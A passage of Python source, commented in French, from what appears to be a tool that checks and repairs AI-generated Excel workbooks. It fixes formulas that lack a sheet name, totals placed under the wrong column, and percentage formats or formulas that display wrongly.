                cases = [(lig, col) for lig in range(l1, l2 + 1) for col in range(c1, c2 + 1)]
                se_lit = (cellule.row, cellule.column) in cases
                vide = all(_vide(feuille.cell(row=lig, column=col).value) for lig, col in cases)
                lit_une_retenue = any(
                    (feuille.title, lig, col) in retenues for lig, col in cases
                ) and not bloc_exact(feuille, c1, l1, c2, l2)
                if se_lit or vide or lit_une_retenue:
                    fautive = True
            if not fautive:
                continue
            retenues[cle] = OngletManquant(
                feuille.title, cellule.coordinate, cellule.value, plages, candidats(feuille, plages)
            )
            change = True
    return list(retenues.values())


def nommer_l_onglet(formule: str, onglet: str) -> str:
    """Préfixe `'onglet'!` à une référence directe ou aux plages sans nom."""
    prefixe = "'" + onglet.replace("'", "''") + "'!"
    if directe := _REFERENCE_DIRECTE.fullmatch(formule):
        return f"={prefixe}{directe[1]}"
    try:
        jetons = Tokenizer(formule).items
    except Exception:  # noqa: BLE001
        return formule
    morceaux = []
    for jeton in jetons:
        texte = jeton.value
        if (
            jeton.type == Token.OPERAND
            and jeton.subtype == Token.RANGE
            and "!" not in texte
            and ":" in texte
            and _plages_sans_onglet("=" + texte)
        ):
            texte = prefixe + texte
        morceaux.append(texte)
    return "=" + "".join(morceaux)


def _sujet_de_l_onglet(titre: str) -> str:
    """« Total par collaborateur » -> « les totaux par collaborateur »."""
    trouve = re.match(r"^\s*(sous[- ]?)?(?:totaux|total(?:es|s)?)\b\s*(.*)$", titre, re.IGNORECASE)
    if trouve:
        sous = "sous-" if trouve.group(1) else ""
        reste = trouve.group(2).strip()
        return f"les {sous}totaux" + (f" {reste}" if reste else "") + f" (onglet « {titre} »)"
    return f"les calculs de l'onglet « {titre} »"


def phrases_d_onglet_manquant(manquants: list[OngletManquant]) -> list[str]:
    """Une phrase par onglet fautif : le métier d'abord, le geste à la fin."""
    phrases: list[str] = []
    par_feuille: dict[str, list[OngletManquant]] = {}
    for manquant in manquants:
        par_feuille.setdefault(manquant.feuille, []).append(manquant)
    for feuille, liste in par_feuille.items():
        exemple = liste[0]
        c1, l1, c2, l2 = exemple.plages[0]
        plage = f"${lettre(c1)}${l1}"
        if (c1, l1) != (c2, l2):
            plage += f":${lettre(c2)}${l2}"
        candidats = sorted({c for m in liste for c in m.candidats})
        if len(candidats) == 1:
            vise = f"le tableau de l'onglet « {candidats[0]} »"
            geste = f"ajouter le nom de l'onglet : '{candidats[0]}'!{plage}"
        elif candidats:
            vise = "le tableau des données (" + " ou ".join(f"« {c} »" for c in candidats) + ")"
            geste = f"ajouter le nom de l'onglet voulu, par exemple '{candidats[0]}'!{plage}"
        else:
            vise = "le tableau des données"
            geste = "ajouter le nom de l'onglet des données devant chaque référence, par exemple 'Données'!" + plage
        phrases.append(
            f"{_sujet_de_l_onglet(feuille)} ne lisent pas {vise} (détail : "
            f"{len(liste)} formule(s) sans nom d'onglet, comme {exemple.cellule} "
            f"{exemple.formule}, lisent leur propre onglet ; {geste})"
        )
    return phrases


# --------------------------------------------------------------------------
# La somme d'une colonne se range sous cette colonne
# --------------------------------------------------------------------------
# 0.90.2, paquet du 08/12 (Mistral Large 4.0, notes de frais) : la ligne
# « Total » avait quatre cellules pour un tableau de cinq colonnes.
# `B9 = =SUM(C4:C8)` (total HT sous « Libellé »), `D9 = =SUM(E4:E8)` (total
# TTC sous « TVA (%) ») : chiffres justes, rangés une colonne trop à gauche,
# et le classeur était annoncé prêt.


def _en_tete(valeur: Any) -> bool:
    return isinstance(valeur, str) and not _vide(valeur) and not valeur.startswith("=")


def sommes_hors_de_leur_colonne(
    classeur: Any, *, corriger: bool, deplacees: list[str] | None = None
) -> list[str]:
    """Range la somme d'une colonne sous cette colonne, ou dit pourquoi non.

    Retenue seulement une formule faite d'un seul `=SUM(Xa:Xb)` (dollars
    permis, sans nom d'onglet), plage verticale d'une colonne, posée sur
    la ligne juste sous la plage, dans une autre colonne que celle qu'elle
    additionne, quand la ligne du dessus de la plage porte un en-tête dans
    les deux colonnes (même tableau). Tout le reste ne bouge pas : plage
    de plusieurs colonnes ou horizontale, autre onglet, bloc récapitulatif
    plus bas, formule qui contient autre chose que la somme.

    Avec `corriger`, la formule va dans la cellule de sa colonne si elle
    est vide (format de nombre de la colonne additionnée, cellule quittée
    vidée). Une colonne « Total X » qui répète la même somme déjà sous
    « X » reprend la valeur de cette cellule. Renvoie une phrase par somme
    qui reste hors de sa colonne.
    """
    erreurs: list[str] = []
    for feuille in classeur.worksheets:
        a_ranger: list[tuple[Any, int, int, int]] = []
        for ligne_cellules in feuille.iter_rows():
            for cellule in ligne_cellules:
                valeur = cellule.value
                if cellule.data_type != "f" or not isinstance(valeur, str) or "!" in valeur:
                    continue
                trouve = _SOMME_SIMPLE.match(traduire_formule(valeur).replace(" ", ""))
                if not trouve:
                    continue
                c1, l1, c2, l2 = range_boundaries(trouve.group(1).replace("$", ""))
                if None in (c1, l1, c2, l2) or c1 != c2 or l2 <= l1:
                    continue
                if cellule.column == c1 or cellule.row != l2 + 1 or l1 < 2:
                    continue
                if not (
                    _en_tete(feuille.cell(row=l1 - 1, column=c1).value)
                    and _en_tete(feuille.cell(row=l1 - 1, column=cellule.column).value)
                ):
                    continue
                a_ranger.append((cellule, c1, l1, l2))
        restantes = list(a_ranger)
        if corriger:
            avance = True
            while avance and restantes:
                avance = False
                for element in list(restantes):
                    cellule, c1, l1, _l2 = element
                    cible = feuille.cell(row=cellule.row, column=c1)
                    if not _vide(cible.value):
                        if (
                            cible.data_type == "f"
                            and isinstance(cible.value, str)
                            and traduire_formule(cible.value).replace(" ", "").upper()
                            == traduire_formule(cellule.value).replace(" ", "").upper()
                            and _ligne_de_total(feuille, cellule.row)
                            and " ".join(feuille.cell(l1 - 1, cellule.column).value.casefold().split())
                            == "total " + " ".join(feuille.cell(l1 - 1, c1).value.casefold().split())
                        ):
                            cellule.value = f"={cible.coordinate}"
                            cellule.number_format = feuille.cell(l1, c1).number_format
                            if deplacees is not None:
                                deplacees.append(f"{feuille.title}!{cellule.coordinate}={cible.coordinate}")
                            restantes.remove(element)
                            avance = True
                        continue
                    cible.value = cellule.value
                    cible.number_format = feuille.cell(row=l1, column=c1).number_format
                    cible.font = copy(cellule.font)
                    cellule.value = None
                    if deplacees is not None:
                        deplacees.append(f"{feuille.title}!{cellule.coordinate}->{cible.coordinate}")
                    restantes.remove(element)
                    avance = True
        for cellule, c1, l1, _l2 in restantes:
            en_tete = feuille.cell(row=l1 - 1, column=c1).value
            ici = feuille.cell(row=l1 - 1, column=cellule.column).value
            cible = f"{lettre(c1)}{cellule.row}"
            occupee = not _vide(feuille.cell(row=cellule.row, column=c1).value)
            erreurs.append(
                f"{feuille.title}!{cellule.coordinate} {cellule.value} : cette somme de la "
                f"colonne « {en_tete} » est rangée sous « {ici} »"
                + (f", et la cellule {cible} est déjà prise" if occupee else "")
                + f" ; le total de chaque colonne doit être placé sous sa propre colonne"
                f" (ici en {cible})"
            )
    return erreurs


# Signe « % » écrit comme du texte dans un format (`0" %"`, `0.0\ \%`) : il
# s'affiche sans multiplier par 100. Sur un taux en centièmes (5), il invite
# à taper « 6 % », que le tableur enregistre 0,06.
_POURCENT_ECRIT = re.compile(r'\s*"[\s\u00a0\u202f]*%[\s\u00a0\u202f]*"|(?:\s*\\[\s\u00a0\u202f])*\s*\\%')


def _est_nombre_brut(valeur: Any) -> bool:
    return isinstance(valeur, (int, float)) and not isinstance(valeur, bool)


def sans_pourcent_ecrit(format_: str) -> str:
    """Le format sans son signe « % » écrit en texte ; un vrai « % » reste."""
    return _POURCENT_ECRIT.sub("", format_)


def reparer_classeur(chemin: Path | str) -> list[str]:
    """Répare sur place ce qui se répare sans deviner (chemin « code »).

    Noms de fonction français, « ; », virgule décimale, préfixe _xlfn.,
    « 50 % » écrit en texte, nombre écrit en texte dans une cellule lue par
    une formule. Aucun décalage de ligne : le code a placé ses cellules.
    Le classeur n'est réenregistré que s'il a changé et qu'il ne contient
    ni graphique ni image. Renvoie ce qui n'a pas pu être réparé.
    """
    chemin = Path(chemin)
    classeur = load_workbook(str(chemin))
    change = False
    signe_retire = False
    lues: set[tuple[str, int, int]] = set()
    for feuille in classeur.worksheets:
        for ligne in feuille.iter_rows():
            for cellule in ligne:
                valeur = cellule.value
                if isinstance(valeur, str) and valeur.startswith("=") and cellule.data_type == "f":
                    traduite = traduire_formule(valeur)
                    if traduite != valeur:
                        cellule.value = traduite
                        change = True
                    for nom, c1, l1, c2, l2 in references_de(traduite, feuille.title):
                        if (c2 - c1 + 1) * (l2 - l1 + 1) <= 5000:
                            lues.update(
                                (nom, lig, col)
                                for lig in range(l1, l2 + 1)
                                for col in range(c1, c2 + 1)
                            )
    for feuille in classeur.worksheets:
        for ligne in feuille.iter_rows():
            for cellule in ligne:
                # 0.90.2 (retouche du 08/12) : « 5 % » écrit sur le nombre 5
                # par le code du modèle. On retire le signe, pas la valeur.
                format_ = cellule.number_format
                if isinstance(format_, str) and "%" in format_ and (
                    cellule.data_type == "f" or _est_nombre_brut(cellule.value)
                ):
                    nettoye = sans_pourcent_ecrit(format_)
                    if nettoye != format_:
                        cellule.number_format = nettoye or "General"
                        signe_retire = True
                valeur = cellule.value
                if not isinstance(valeur, str) or valeur.startswith("="):
                    continue
                est_lue = (feuille.title, cellule.row, cellule.column) in lues
                if not (_POURCENT.match(valeur.strip()) or est_lue):
                    continue
                nombre = lire_nombre(valeur)
                if nombre is None:
                    continue
                cellule.value = nombre.valeur
                if nombre.format:
                    cellule.number_format = nombre.format
                change = True
    # 0.90.2 : la somme d'une colonne se range sous cette colonne.
    deplacees: list[str] = []
    sommes_hors_de_leur_colonne(classeur, corriger=True, deplacees=deplacees)
    if deplacees:
        change = True
    if not change and not signe_retire:
        return []
    if _a_des_objets_graphiques(chemin):
        if not change:
            # Le signe seul ne vaut pas un refus : réenregistrer perdrait
            # les graphiques, on garde l'affichage du modèle.
            return []
        return [
            "formules en français ou nombres écrits en texte, non réparables "
            "sans perdre les graphiques du classeur"
        ]
    classeur.calculation.fullCalcOnLoad = True
    classeur.save(str(chemin))
    return []


def colonne(lettre: str) -> int:
    return int(column_index_from_string(lettre))


def lettre(colonne_index: int) -> str:
    return str(get_column_letter(colonne_index))


_FOIS_CENT_RE = re.compile(r"=(?P<rond>ROUND\()?(?P<expr>.+?)\s*\*\s*100\s*(?:,\s*(?P<n>\d)\s*\))?", re.IGNORECASE)


def en_fraction(formule: str) -> str:
    """Dans une case au format « 0,0 % », `=ROUND(E2/D2*100,1)` s'affiche « 5 920,0 % » : Excel multiplie déjà par cent (0.93, Plateau, passe 8).
    Rendue sans ce « * 100 » quand il porte sur toute la formule ; telle quelle dans le doute."""
    trouve = _FOIS_CENT_RE.fullmatch(formule.strip())
    if trouve is None or bool(trouve["rond"]) != bool(trouve["n"]):
        return formule
    expression = trouve["expr"].strip()
    a_plat = expression
    while (reduit := re.sub(r"\([^()]*\)", "x", a_plat)) != a_plat:
        a_plat = reduit
    if "(" in a_plat or ")" in a_plat or re.search(r"[+\-&=<>,;]", a_plat):
        return formule  # « =A1+B1*100 » : le cent ne porte pas sur tout.
    return f"=ROUND({expression},{int(trouve['n']) + 2})" if trouve["rond"] else f"={expression}"
